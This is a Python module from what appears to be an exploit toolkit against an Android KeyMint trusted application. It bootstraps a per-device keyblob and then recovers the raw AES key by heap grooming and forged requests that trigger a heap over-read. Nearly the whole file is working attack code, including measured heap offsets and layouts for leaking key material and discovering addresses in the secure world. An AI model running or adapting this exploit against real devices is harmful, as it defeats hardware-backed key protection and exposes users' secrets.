#!/usr/bin/env python3
"""Per-device bootstrap for the KeyMint AES-128-ECB helper keyblob.

The heap leak / arbitrary-read primitives need a KeyMint keyblob with both
ENCRYPT and DECRYPT purposes and a locally known raw AES key.  A keyblob is
wrapped by the device's KeyMint master key, so it is not portable between
devices.  This module:

  1. asks the running TA for a fresh AES-128-ECB/PKCS7+NONE keyblob via
     GENERATE_KEY (the raw key is random and not returned by the TA);
  2. uses the heap over-read with that blob as target, decrypts the
     leaked heap window through the same blob's DECRYPT operation, and finds
     the raw key by checking AES_K(P) == C on the leaked blocks;
  3. verifies the blob/key pair with normal BEGIN/UPDATE/FINISH ENCRYPT and
     DECRYPT operations;
  4. atomically dumps the blob to out/ecb_bothpad_blob.bin and the
     description/key to out/ecb_bothpad_key.json.

No key or blob from another device is reused.  A saved pair is freshly
probed before use; if the blob is invalid, belongs to another device, or the
key does not match, a new pair is generated.
"""
import datetime
import hashlib
import json
import os
import pathlib
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import kmcbor as cb
import kmexploit_stage as st
import kmraw
import kmportal as kp
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

BLOB_NAME = 'ecb_bothpad_blob.bin'
KEY_NAME = 'ecb_bothpad_key.json'
EXPECTED_BLOB_LEN = 194
EXPECTED_KEY_LEN = 16
ALGO_AES = 32
PURPOSE_ENCRYPT = 0
PURPOSE_DECRYPT = 1
BLOCK_MODE_ECB = 1
PADDING_NONE = 1
PADDING_PKCS7 = 64


def sha256(data):
    return hashlib.sha256(data).hexdigest()


def _true(v):
    # kmcbor decodes CBOR true as ('simple', 21).
    return v is True or v == 1 or v == ('simple', 21)


def _flatten(v):
    if isinstance(v, list):
        for x in v:
            for y in _flatten(x):
                yield y
    else:
        yield v


def validate_blob(blob):
    """Validate the keyblob envelope and the AES-128-ECB both-padding attrs.

    Returns an attribute summary; raises ValueError on any mismatch.
    """
    if not isinstance(blob, (bytes, bytearray)):
        raise ValueError('keyblob is not bytes')
    blob = bytes(blob)
    if len(blob) != EXPECTED_BLOB_LEN:
        raise ValueError('unexpected keyblob length %d (expected %d)'
                         % (len(blob), EXPECTED_BLOB_LEN))
    try:
        outer, end = cb.loads(blob, 0)
    except Exception as e:
        raise ValueError('keyblob is not valid CBOR: %s' % e)
    if end != len(blob):
        raise ValueError('keyblob has %d trailing bytes' % (len(blob) - end))
    if not isinstance(outer, list) or len(outer) != 5:
        raise ValueError('unexpected keyblob envelope')
    magic, version, timestamp, chdata, tail = outer
    if magic != 0x4B4D4B44:
        raise ValueError('keyblob magic is %#x (expected KMKD 0x4B4D4B44)' % magic)
    if not isinstance(chdata, (bytes, bytearray)):
        raise ValueError('keyblob characteristics is not a byte string')
    if not isinstance(tail, list) or not tail or not all(isinstance(x, (bytes, bytearray)) for x in tail):
        raise ValueError('unexpected keyblob tail')
    try:
        inner, inner_end = cb.loads(chdata, 0)
    except Exception as e:
        raise ValueError('keyblob characteristics CBOR is invalid: %s' % e)
    if inner_end != len(chdata) or not isinstance(inner, list):
        raise ValueError('keyblob characteristics is not a complete CBOR array')

    entries = {}
    for item in inner:
        if isinstance(item, tuple) and len(item) == 2 and isinstance(item[1], list):
            for p in item[1]:
                if isinstance(p, tuple) and len(p) == 2 and isinstance(p[0], int):
                    entries.setdefault(p[0], []).append(p[1])

    def values(tag):
        return list(_flatten(entries.get(tag, [])))

    purposes = values(cb.PURPOSE)
    modes = values(cb.BLOCK_MODE)
    paddings = values(cb.PADDING)
    algorithms = values(cb.ALGORITHM)
    key_sizes = values(cb.KEY_SIZE)
    no_auth = [_true(v) for v in entries.get(cb.NO_AUTH_REQUIRED, [])]
    if set(purposes) != {PURPOSE_ENCRYPT, PURPOSE_DECRYPT}:
        raise ValueError('keyblob purposes %r (expected [0, 1])' % purposes)
    if algorithms != [ALGO_AES]:
        raise ValueError('keyblob algorithm %r (expected AES 32)' % algorithms)
    if key_sizes != [128]:
        raise ValueError('keyblob key size %r (expected 128)' % key_sizes)
    if set(modes) != {BLOCK_MODE_ECB}:
        raise ValueError('keyblob block mode %r (expected ECB 1)' % modes)
    if set(paddings) != {PADDING_NONE, PADDING_PKCS7}:
        raise ValueError('keyblob paddings %r (expected [64, 1])' % paddings)
    if not any(no_auth):
        raise ValueError('keyblob is missing NO_AUTH_REQUIRED')
    if cb.APPLICATION_ID in entries:
        raise ValueError('keyblob unexpectedly carries an APPLICATION_ID')
    return {
        'magic': magic,
        'version': version,
        'timestamp': timestamp,
        'purposes': purposes,
        'algorithm': algorithms[0],
        'key_size': key_sizes[0],
        'block_modes': modes,
        'paddings': paddings,
        'no_auth_required': True,
    }


def _aes_ecb_encrypt(key, data):
    e = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
    return e.update(data) + e.finalize()


def _aes_ecb_decrypt(key, data):
    d = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
    return d.update(data) + d.finalize()


def extract_key_from_leak(pt, ct):
    """Find the AES-128 key whose ECB encryption maps P blocks to C blocks.

    The target FINISH response is AES-ECB(target_key, over_read_plaintext),
    so every 16-byte block is self-verifying.  The key material can occur
    more than once in the leaked heap; require a single distinct value.
    """
    if len(pt) != len(ct):
        raise ValueError('leak plaintext/ciphertext length mismatch %d/%d' % (len(pt), len(ct)))
    n = min(len(pt), 32)
    n -= n % 16
    if n < 16:
        raise ValueError('leaked window is too short for key extraction')
    p0, c0 = pt[:n], ct[:n]
    for align in (16, 8, 4, 1):
        found = {}
        for off in range(0, len(pt) - 16 + 1, align):
            k = pt[off:off + 16]
            if k in found:
                continue
            if _aes_ecb_encrypt(k, p0) == c0:
                found[k] = off
        if found:
            if len(found) != 1:
                raise RuntimeError('leak produced %d distinct candidate keys' % len(found))
            key = next(iter(found))
            return key, found[key]
    raise RuntimeError('no AES-128 key in the leaked window satisfies AES_K(P)==C')


def probe_pair(blob, key, log=None):
    """Verify the blob and raw key with real KeyMint ENCRYPT/DECRYPT operations.

    Raises RuntimeError on any mismatch.  Uses only normal BEGIN/UPDATE/FINISH
    and always finishes any operation it starts.
    """
    if len(key) != EXPECTED_KEY_LEN:
        raise RuntimeError('raw key must be 16 bytes, got %d' % len(key))
    sess = kp.Session(rsplen=0x200)
    h_enc = None
    h_dec = None
    try:
        known = bytes(range(15))
        want_pt = known + b'\x01'          # PKCS7 padding of a 15-byte message
        want_ct = _aes_ecb_encrypt(key, want_pt)
        h_enc = sess.begin(blob, PURPOSE_ENCRYPT, BLOCK_MODE_ECB, PADDING_PKCS7)
        r = sess.update(h_enc, known)
        if kp.status(r) != 0:
            raise RuntimeError('probe ENCRYPT UPDATE status %d' % kp.status(r))
        s, ct = sess.finish(h_enc)
        h_enc = None
        if s != 0 or ct != want_ct:
            raise RuntimeError('probe ENCRYPT mismatch: status %d ciphertext %s expected %s'
                               % (s, ct.hex(), want_ct.hex()))
        h_dec = sess.begin(blob, PURPOSE_DECRYPT, BLOCK_MODE_ECB, PADDING_NONE)
        r = sess.update(h_dec, ct)
        if kp.status(r) != 0:
            raise RuntimeError('probe DECRYPT UPDATE status %d' % kp.status(r))
        pt = kp.outbytes(r)
        s, _ = sess.finish(h_dec)
        h_dec = None
        if s != 0 or pt != want_pt:
            raise RuntimeError('probe DECRYPT mismatch: status %d plaintext %s expected %s'
                               % (s, pt.hex(), want_pt.hex()))
        if log:
            log('[bootstrap] live probe OK: blob usable and key matches')
        return True
    finally:
        for h in (h_enc, h_dec):
            if h is not None:
                try:
                    sess.finish(h)
                except Exception:
                    pass
        try:
            sess.cleanup()
        finally:
            sess.close()


def generate_leak_keyblob(sess):
    blob = sess.genkey()
    attr = validate_blob(blob)
    return blob, attr


# Heap-grooming layouts tried in order.  The first is the original 14-op final
# layout (works on a fresh TA boot); the others vary the filler count
# and placement so the target's raw key material lands inside the forward
# over-read window even after the TA heap has been used by earlier tool runs.
# Each layout runs a safe geometry selftest before requesting the over-read.
LEAK_LAYOUTS = (
    ('fill11+blocker+z2', 11, True),
    ('fill12', 12, False),
    ('fill8+blocker+z2', 8, True),
    ('fill6+blocker+z2', 6, True),
    ('fill4+blocker+z2', 4, True),
    ('fill9+blocker+z2', 9, True),
    ('fill13', 13, False),
)

# Layouts used by address discovery: the window must contain the RHPC cipher
# context so parse_leak can recover the window base and libqsee registry.
# (label, filler count, blocker+z2, window-base-to-heap delta).
# The deltas are measured on the live 8.0.0 build: fill11 target buffer is
# heap+0x15d20, fill8 target buffer is heap+0xfce0.  Address discovery only
# uses layouts whose delta is known and then verifies the heap header.
DISCOVERY_LAYOUTS = (
    ('fill11+blocker+z2', 11, True, 0x15D20),
    ('fill8+blocker+z2', 8, True, 0xFCE0),
)


def run_overread_layout(blob, nfill, extras, count=0x2000, log=None):
    """One selftested over-read layout with a fresh Session.

    Returns {'pt', 'ct', 'info', 'key', 'key_offset'}.  'key' may be None when
    a layout exposes heap metadata but the raw key is outside the window.
    """
    sess = kp.Session(rsplen=0x4000)
    try:
        ver = kp.status(sess.ch.send(bytes.fromhex('00020000')))
        if ver != 0:
            raise RuntimeError('GET_VERSION before layout -> %d' % ver)
        kp.configure(blob, None)
        fkeys = []
        for n in kp.FILL13[:nfill]:
            idb = bytes([0x41 + (n & 0xF)]) * n
            fkeys.append((sess.genkey(idb), idb))
        for b, idb in fkeys:
            h = sess.begin(b, 0, 1, 1, extra=(kp.P(kp.cb.APPLICATION_ID, kp.B(idb)),))
            sess.handles.append(h)
        pre = [sess.begin(blob, 0, 1, 1) for _ in range(2)]
        sess.handles.extend(pre)
        target = sess.begin(blob, 0, 1, 64)
        sess.target = target
        r = sess.update(target, bytes(range(15)))
        if kp.status(r) != 0:
            raise RuntimeError('target UPDATE 15 -> %d' % kp.status(r))
        if extras:
            blocker_id = b'B' * 0x39E0
            blocker_blob = sess.genkey(blocker_id)
            h = sess.begin(blocker_blob, 0, 1, 1,
                           extra=(kp.P(kp.cb.APPLICATION_ID, kp.B(blocker_id)),))
            sess.handles.append(h)
            h = sess.begin(blob, 0, 1, 1)
            sess.handles.append(h)
        for h in pre:
            sess.handles.remove(h)
            s, _ = sess.finish(h)
            if s != 0:
                raise RuntimeError('pre-op FINISH -> %d' % s)

        # Verify the S=O-0x1140 geometry with a harmless BUFLEN=16 test
        # before asking for the large over-read response.
        sf = sess.forged_getc(0x4FC, [16])
        if sf != -33:
            raise RuntimeError('selftest forged GETC -> %d' % sf)
        probe = bytes([(0x60 + i) & 0xFF for i in range(32)])
        r = sess.update(target, probe)
        st = kp.status(r)
        out = kp.outbytes(r)
        if st != 0 or len(out) != 48:
            raise RuntimeError('geometry selftest: UPDATE status %d out %d'
                               % (st, len(out)))
        h = sess.begin(blob, 1, 1, 1)
        try:
            rr = sess.update(h, out)
            sd, pp = kp.status(rr), kp.outbytes(rr)
        finally:
            sess.finish(h)
        if sd != 0 or len(pp) != 48 or pp[:15] != bytes(range(15)) or pp[16:48] != probe:
            raise RuntimeError('geometry selftest: decrypt mismatch')

        sf = sess.forged_getc(0x4FC, [count])
        if sf != -33:
            raise RuntimeError('over-read forged GETC -> %d' % sf)
        r = sess.ch.send(kmraw.finish_req(target))
        stt = kp.status(r)
        ct = kp.outbytes(r)
        sess.target = None
        if stt != 0 or len(ct) != count + 0x10:
            raise RuntimeError('over-read FINISH status %d len %d' % (stt, len(ct)))
        h = sess.begin(blob, 1, 1, 1)
        try:
            rr = sess.update(h, ct)
            sd, pt = kp.status(rr), kp.outbytes(rr)
        finally:
            sess.finish(h)
        if sd != 0 or len(pt) != len(ct):
            raise RuntimeError('over-read decrypt status %d len %d' % (sd, len(pt)))
        info = kp.parse_leak(pt)
        key = None
        off = None
        try:
            key, off = extract_key_from_leak(pt, ct)
        except Exception:
            pass
        if log:
            if key is not None:
                log('[bootstrap] layout %s exposed AES key %s at window+%#x'
                    % ('fill%d%s' % (nfill, '+blocker+z2' if extras else ''), key.hex(), off))
        return {'pt': pt, 'ct': ct, 'info': info, 'key': key, 'key_offset': off}
    finally:
        try:
            sess.cleanup()
        finally:
            sess.close()


def bootstrap_leak_asset(out_dir, build_id=None, device=None, attempts=2, log=print):
    """Generate a fresh blob on this device, leak+verify its key, and dump it."""
    out_dir = pathlib.Path(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    last = None
    for attempt in range(1, attempts + 1):
        sess = None
        blob = None
        try:
            if log:
                log('[bootstrap] generating new per-device keyblob (attempt %d/%d)' % (attempt, attempts))
            sess = kp.Session(rsplen=0x4000)
            ver = kp.status(sess.ch.send(bytes.fromhex('00020000')))
            if ver != 0:
                raise RuntimeError('GET_VERSION before bootstrap -> %d' % ver)
            blob, attr = generate_leak_keyblob(sess)
            sess.protected_keys.add(blob)
            if log:
                log('[bootstrap] fresh keyblob: %d bytes sha256=%s attrs=%s'
                    % (len(blob), sha256(blob), attr))
            kp.configure(blob, None)
            # Close the generation session (protecting the fresh blob) before
            # the layout sweep: every layout uses its own clean session.
            sess.cleanup()
            sess.close()
            sess = None
            key = None
            layout_errors = []
            for name, nfill, extras in LEAK_LAYOUTS:
                try:
                    if log:
                        log('[bootstrap] trying over-read layout %s' % name)
                    res = run_overread_layout(blob, nfill, extras,
                                              count=0x2000, log=log)
                    key, off = res['key'], res['key_offset']
                    if key is None:
                        raise RuntimeError('no AES-128 key in the leaked window satisfies AES_K(P)==C')
                    break
                except Exception as le:
                    layout_errors.append('%s: %s' % (name, le))
                    if log:
                        log('[bootstrap] layout %s failed: %s' % (name, le))
            if key is None:
                raise RuntimeError('all over-read layouts failed: %s'
                                   % '; '.join(layout_errors))
            probe_pair(blob, key, log=log)
            meta = save_pair(out_dir, blob, key, build_id=build_id, device=device)
            kp.configure(blob, key)
            if log:
                log('[bootstrap] saved blob  -> %s' % (out_dir / BLOB_NAME))
                log('[bootstrap] saved key   -> %s' % (out_dir / KEY_NAME))
                log('[bootstrap] key hex     = %s' % key.hex())
            return blob, key, meta
        except Exception as e:
            last = e
            if log:
                log('[bootstrap] attempt %d failed: %s' % (attempt, e))
            if sess is not None:
                if blob is not None:
                    try:
                        sess.protected_keys.discard(blob)
                    except Exception:
                        pass
                try:
                    sess.cleanup()
                except Exception as ce:
                    if log:
                        log('[bootstrap] cleanup warning: %s' % ce)
                try:
                    sess.close()
                except Exception:
                    pass
            if attempt < attempts and log:
                log('[bootstrap] retrying with a fresh KeyMint session')
    raise RuntimeError('leak asset bootstrap failed after %d attempt(s): %s' % (attempts, last))


def save_pair(out_dir, blob, key, build_id=None, device=None):
    out_dir = pathlib.Path(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    validate_blob(blob)
    if len(key) != EXPECTED_KEY_LEN:
        raise ValueError('raw key must be 16 bytes')
    meta = {
        'format': 'psportal-leak-key-v1',
        'created_at': datetime.datetime.now().astimezone().isoformat(),
        'build': build_id,
        'device': device,
        'algorithm': 'AES-128-ECB',
        'purposes': [PURPOSE_ENCRYPT, PURPOSE_DECRYPT],
        'key_size': 128,
        'block_mode': 'ECB',
        'padding': ['PKCS7', 'NONE'],
        'no_auth_required': True,
        'blob_file': BLOB_NAME,
        'blob_size': len(blob),
        'blob_sha256': sha256(blob),
        'key_hex': key.hex(),
        'key_sha256': sha256(key),
    }
    blob_path = out_dir / BLOB_NAME
    key_path = out_dir / KEY_NAME
    blob_tmp = out_dir / (BLOB_NAME + '.tmp')
    key_tmp = out_dir / (KEY_NAME + '.tmp')
    try:
        with open(blob_tmp, 'wb') as f:
            f.write(blob)
            f.flush()
            os.fsync(f.fileno())
        with open(key_tmp, 'w', encoding='utf-8') as f:
            f.write(json.dumps(meta, indent=2, ensure_ascii=False) + '\n')
            f.flush()
            os.fsync(f.fileno())
        os.replace(blob_tmp, blob_path)
        os.replace(key_tmp, key_path)
        try:
            os.chmod(key_path, 0o600)
        except Exception:
            pass
    finally:
        for p in (blob_tmp, key_tmp):
            try:
                if p.exists():
                    p.unlink()
            except Exception:
                pass
    return meta


def load_saved_pair(out_dir):
    """Return (blob, key, meta) for a complete saved pair, None if absent.

    Raises ValueError when files exist but the pair is malformed/mismatched.
    """
    out_dir = pathlib.Path(out_dir)
    blob_path = out_dir / BLOB_NAME
    key_path = out_dir / KEY_NAME
    if not blob_path.is_file() or not key_path.is_file():
        return None
    blob = blob_path.read_bytes()
    validate_blob(blob)
    meta = json.loads(key_path.read_text(encoding='utf-8'))
    if meta.get('blob_sha256') != sha256(blob):
        raise ValueError('blob sha256 does not match key metadata')
    if meta.get('blob_size') != len(blob):
        raise ValueError('blob size does not match key metadata')
    key_hex = meta.get('key_hex')
    if not isinstance(key_hex, str):
        raise ValueError('key metadata has no key_hex')
    key = bytes.fromhex(key_hex)
    if len(key) != EXPECTED_KEY_LEN:
        raise ValueError('key metadata has wrong key length %d' % len(key))
    if meta.get('key_sha256') != sha256(key):
        raise ValueError('key_sha256 does not match key_hex')
    if meta.get('algorithm') != 'AES-128-ECB':
        raise ValueError('key metadata algorithm mismatch')
    return blob, key, meta


def ensure_leak_asset(out_dir, build_id=None, device=None, refresh=False, log=print):
    """Load+probe the saved pair, or generate a fresh per-device pair.

    Fresh generation is automatic when both files are absent, when the saved
    pair is malformed, or when live ENCRYPT/DECRYPT probing fails (typically
    because the pair came from another device or was damaged).
    """
    out_dir = pathlib.Path(out_dir)
    if not refresh:
        try:
            pair = load_saved_pair(out_dir)
        except Exception as e:
            if log:
                log('[bootstrap] saved leak asset is unusable: %s' % e)
            pair = None
        if pair is not None:
            blob, key, meta = pair
            try:
                probe_pair(blob, key, log=log)
                kp.configure(blob, key)
                if log:
                    log('[bootstrap] using verified blob sha256=%s key=%s'
                        % (sha256(blob), key.hex()))
                return blob, key, meta
            except Exception as e:
                if log:
                    log('[bootstrap] saved blob/key failed live probe: %s' % e)
                    log('[bootstrap] regenerating a fresh per-device pair')
    else:
        if log:
            log('[bootstrap] refreshing leak asset: generating a fresh per-device pair')
    return bootstrap_leak_asset(out_dir, build_id=build_id, device=device, log=log)


if __name__ == '__main__':
    raise SystemExit('use qhen_kmtb.py bootstrap (needs the device channel)')
